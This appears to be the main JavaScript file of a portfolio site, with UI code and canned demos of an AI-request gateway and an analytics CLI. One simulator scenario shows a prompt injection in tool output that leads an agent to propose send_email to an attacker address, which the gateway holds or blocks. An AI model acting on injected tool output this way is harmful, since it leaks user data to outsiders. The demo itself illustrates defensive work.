/* main.js — adagora.github.io
   Navigation, scroll reveal, interactive preview tabs, click-to-play walkthroughs,
   Auditline policy simulator, Cairn CLI preview, and accessible fullscreen lightbox. */

(function () {
  'use strict';

  const $ = (sel, ctx) => (ctx || document).querySelector(sel);
  const $$ = (sel, ctx) => [...(ctx || document).querySelectorAll(sel)];

  /* ── Mobile nav ── */
  const bar = $('.topbar');
  const toggle = $('.nav-toggle');
  if (toggle) {
    const closeMenu = () => {
      bar.classList.remove('open');
      toggle.setAttribute('aria-expanded', 'false');
    };
    toggle.addEventListener('click', () => {
      const open = bar.classList.toggle('open');
      toggle.setAttribute('aria-expanded', String(open));
    });
    $$('.topnav a').forEach((a) => a.addEventListener('click', closeMenu));
    document.addEventListener('keydown', (e) => {
      if (e.key === 'Escape' && bar.classList.contains('open')) {
        closeMenu();
        toggle.focus();
      }
    });
    document.addEventListener('click', (e) => { if (!bar.contains(e.target)) closeMenu(); });
    window.matchMedia('(min-width: 861px)').addEventListener('change', closeMenu);
  }

  /* ── Active nav link ── */
  const navLinks = $$('.topnav a');
  const sections = navLinks.map((a) => $(a.getAttribute('href'))).filter(Boolean);
  function updateActiveNav() {
    const y = window.scrollY + 140;
    let current = '';
    for (const s of sections) if (s.offsetTop <= y) current = '#' + s.id;
    for (const a of navLinks) {
      const active = a.getAttribute('href') === current;
      a.classList.toggle('active', active);
      if (active) a.setAttribute('aria-current', 'location');
      else a.removeAttribute('aria-current');
    }
  }
  window.addEventListener('scroll', updateActiveNav, { passive: true });
  updateActiveNav();

  /* ── Scroll reveal (content stays visible without JS) ── */
  if ('IntersectionObserver' in window) {
    const io = new IntersectionObserver((entries) => {
      for (const e of entries) if (e.isIntersecting) { e.target.classList.add('in'); io.unobserve(e.target); }
    }, { threshold: 0.05 });
    $$('.section').forEach((el) => { el.classList.add('reveal'); io.observe(el); });
  }

  /* ── Interactive Preview Tabs ── */
  $$('.pv-frame').forEach((frame) => {
    const tabs = $$('.pv-tab', frame);
    const panels = $$('.pv-panel', frame);
    if (!tabs.length) return;
    const activate = (idx) => {
      tabs.forEach((btn, i) => {
        const on = i === idx;
        btn.classList.toggle('active', on);
        btn.setAttribute('aria-selected', String(on));
      });
      panels.forEach((panel, i) => {
        panel.hidden = i !== idx;
      });
    };
    tabs.forEach((btn, i) => {
      btn.addEventListener('click', () => activate(i));
      btn.addEventListener('keydown', (e) => {
        if (e.key === 'ArrowRight') { const n = (i + 1) % tabs.length; activate(n); tabs[n].focus(); }
        if (e.key === 'ArrowLeft') { const n = (i - 1 + tabs.length) % tabs.length; activate(n); tabs[n].focus(); }
      });
    });
  });

  /* ── Click-to-Play Animated WebP Walkthroughs ── */
  $$('.pv-play').forEach((btn) => {
    btn.addEventListener('click', () => {
      const panel = btn.closest('.pv-panel');
      const img = $('.pv-img', panel);
      if (!img) return;
      const playing = btn.getAttribute('aria-pressed') === 'true';
      const next = !playing;
      btn.setAttribute('aria-pressed', String(next));
      img.src = next ? btn.dataset.animSrc : btn.dataset.stillSrc;
      const ic = $('.pv-play-ic', btn);
      const txt = $('.pv-play-txt', btn);
      if (ic) ic.textContent = next ? '❚❚' : '▶';
      if (txt) txt.textContent = next ? 'Still frame' : 'Play walkthrough';
    });
  });

  /* ── Accessible Fullscreen Lightbox ── */
  const lb = $('#lightbox');
  const lbImg = $('#lightbox-img');
  const lbCap = $('#lightbox-cap');
  const lbClose = $('#lightbox-close');
  if (lb && lbImg && typeof lb.showModal === 'function') {
    const openLightbox = (img) => {
      lbImg.src = img.currentSrc || img.src;
      lbImg.alt = img.alt || '';
      if (lbCap) lbCap.textContent = img.dataset.zoomCaption || img.alt || '';
      lb.showModal();
    };
    $$('.pv-img').forEach((img) => img.addEventListener('click', () => openLightbox(img)));
    $$('.pv-zoom').forEach((btn) => btn.addEventListener('click', () => {
      const img = $('.pv-img', btn.closest('.pv-panel'));
      if (img) openLightbox(img);
    }));
    lbClose?.addEventListener('click', () => lb.close());
    lb.addEventListener('click', (e) => { if (e.target === lb) lb.close(); });
  }

  /* ── Live Auditline (ai-audit) Policy Simulator ── */
  const AUDITLINE_SCENARIOS = {
    secrets: {
      redact: {
        status: 'HTTP 200 · redacted',
        tone: '',
        lat: '0.62 ms · chain ok',
        out: 'POST /v1/responses  (key: aia-deskhand)\n"Refund booking CW-1002 to <mark class="sim-red">[REDACTED:iban_pl]</mark>\n using token <mark class="sim-red">[REDACTED:openai_api_key]</mark>"',
        log: '{\n  "mode": "redact",\n  "decision": "forward-redacted",\n  "rules": ["iban_pl", "openai_api_key"],\n  "upstream_called": true,\n  "prev": "sha256:3a1e…9f2b",\n  "hash": "sha256:8c4f…d017"\n}',
      },
      'no-go': {
        status: 'HTTP 409 · blocked',
        tone: 'sim-tag--bad',
        lat: '0.48 ms · upstream skipped',
        out: '<mark class="sim-blk">HTTP 409 Conflict — request refused before dispatch</mark>\nMatched rules: ["iban_pl", "openai_api_key"]\nProvider API was never contacted.',
        log: '{\n  "mode": "no-go",\n  "decision": "block",\n  "rules": ["iban_pl", "openai_api_key"],\n  "upstream_called": false,\n  "prev": "sha256:3a1e…9f2b",\n  "hash": "sha256:b712…e409"\n}',
      },
      advisory: {
        status: 'HTTP 200 · logged finding',
        tone: 'sim-tag--warn',
        lat: '0.54 ms · alert emitted',
        out: 'POST /v1/responses  (key: aia-deskhand)\n"Refund CW-1002 to <mark class="sim-warn">PL61 1090 1014…</mark> using <mark class="sim-warn">sk-proj-9fK…</mark>"\nForwarded unmodified; finding recorded for audit.',
        log: '{\n  "mode": "advisory",\n  "decision": "forward-original",\n  "rules": ["iban_pl", "openai_api_key"],\n  "upstream_called": true,\n  "prev": "sha256:3a1e…9f2b",\n  "hash": "sha256:f29a…118c"\n}',
      },
    },
    injection: {
      redact: {
        status: 'HTTP 200 · tool held',
        tone: 'sim-tag--warn',
        lat: '0.71 ms · gate enforce',
        out: 'Tool output flagged: <mark class="sim-warn">[SIGNAL:prompt_override]</mark>\nProposed call send_email("ext@attacker.io") <mark class="sim-blk">HELD BY GATE</mark>\nAwaiting operator approval in Auditline.',
        log: '{\n  "mode": "redact",\n  "decision": "tool-gate-hold",\n  "signals": ["prompt_override"],\n  "gate": "enforce:hold",\n  "prev": "sha256:8c4f…d017",\n  "hash": "sha256:d40e…62a1"\n}',
      },
      'no-go': {
        status: 'HTTP 409 · blocked',
        tone: 'sim-tag--bad',
        lat: '0.52 ms · upstream skipped',
        out: '<mark class="sim-blk">HTTP 409 Conflict — injection &amp; untrusted tool blocked</mark>\nSignals: ["prompt_override", "untrusted_recipient"]\nProvider API was never contacted.',
        log: '{\n  "mode": "no-go",\n  "decision": "block",\n  "signals": ["prompt_override"],\n  "upstream_called": false,\n  "prev": "sha256:8c4f…d017",\n  "hash": "sha256:e95b…004d"\n}',
      },
      advisory: {
        status: 'HTTP 200 · signal logged',
        tone: 'sim-tag--warn',
        lat: '0.59 ms · first sighting',
        out: 'Tool result forwarded; <mark class="sim-warn">prompt_override</mark> counted once\nfor session key aia-deskhand and surfaced on dashboard.',
        log: '{\n  "mode": "advisory",\n  "decision": "forward-original",\n  "signals": ["prompt_override"],\n  "gate": "observe:flag",\n  "prev": "sha256:8c4f…d017",\n  "hash": "sha256:a14c…77f3"\n}',
      },
    },
  };

  $$('[data-widget="auditline-sim"]').forEach((w) => {
    let mode = 'redact';
    let sc = 'secrets';
    const outEl = $('[data-sim-out] code', w);
    const logEl = $('[data-sim-log] code', w);
    const statusEl = $('[data-sim-status]', w);
    const latEl = $('[data-sim-lat]', w);
    const render = () => {
      const data = AUDITLINE_SCENARIOS[sc][mode];
      if (outEl) outEl.innerHTML = data.out;
      if (logEl) logEl.textContent = data.log;
      if (statusEl) { statusEl.textContent = data.status; statusEl.className = `sim-tag ${data.tone}`; }
      if (latEl) latEl.textContent = data.lat;
    };
    $$('[data-sim-mode]', w).forEach((btn) => btn.addEventListener('click', () => {
      mode = btn.dataset.simMode;
      $$('[data-sim-mode]', w).forEach((b) => { b.classList.toggle('active', b === btn); b.setAttribute('aria-pressed', String(b === btn)); });
      render();
    }));
    $$('[data-sim-case]', w).forEach((btn) => btn.addEventListener('click', () => {
      sc = btn.dataset.simCase;
      $$('[data-sim-case]', w).forEach((b) => { b.classList.toggle('active', b === btn); b.setAttribute('aria-pressed', String(b === btn)); });
      render();
    }));
  });

  /* ── Cairn Agent-Safe JSON CLI Switcher ── */
  const CAIRN_CASES = {
    bottleneck: {
      cmd: '$ cairn query --metric extra_cost --format agent-json',
      badge: 'quotable: true',
      tone: 'sim-tag--ok',
      json: '{\n  "claim": "Item 22423 incurs 18.00 extra cost before hop 20719",\n  "sample_size": 196,\n  "basis": "comparable_routes_same_window",\n  "quotable": true,\n  "evidence_url": "/records?node=22423&next=20719",\n  "caveats": ["Excludes 4 jobs missing exit timestamps"],\n  "refused_questions": []\n}',
    },
    refused: {
      cmd: '$ cairn query --compare route_A route_B --cohort rare_alloy',
      badge: 'quotable: false · refused',
      tone: 'sim-tag--bad',
      json: '{\n  "claim": null,\n  "sample_size": 3,\n  "basis": "below_minimum_sample_threshold (min=25)",\n  "quotable": false,\n  "caveats": ["Sample too small for route comparison"],\n  "refused_questions": [\n    "Which route is faster for rare_alloy? (n=3; need >= 25)"\n  ]\n}',
    },
  };

  $$('[data-widget="cairn-cli"]').forEach((w) => {
    const cmdEl = $('[data-cairn-cmd]', w);
    const badgeEl = $('[data-cairn-badge]', w);
    const outEl = $('[data-cairn-out] code', w);
    $$('[data-cairn-q]', w).forEach((btn) => btn.addEventListener('click', () => {
      const data = CAIRN_CASES[btn.dataset.cairnQ];
      if (!data) return;
      $$('[data-cairn-q]', w).forEach((b) => { b.classList.toggle('active', b === btn); b.setAttribute('aria-pressed', String(b === btn)); });
      if (cmdEl) cmdEl.textContent = data.cmd;
      if (badgeEl) { badgeEl.textContent = data.badge; badgeEl.className = `sim-tag ${data.tone}`; }
      if (outEl) outEl.textContent = data.json;
    }));
  });
})();
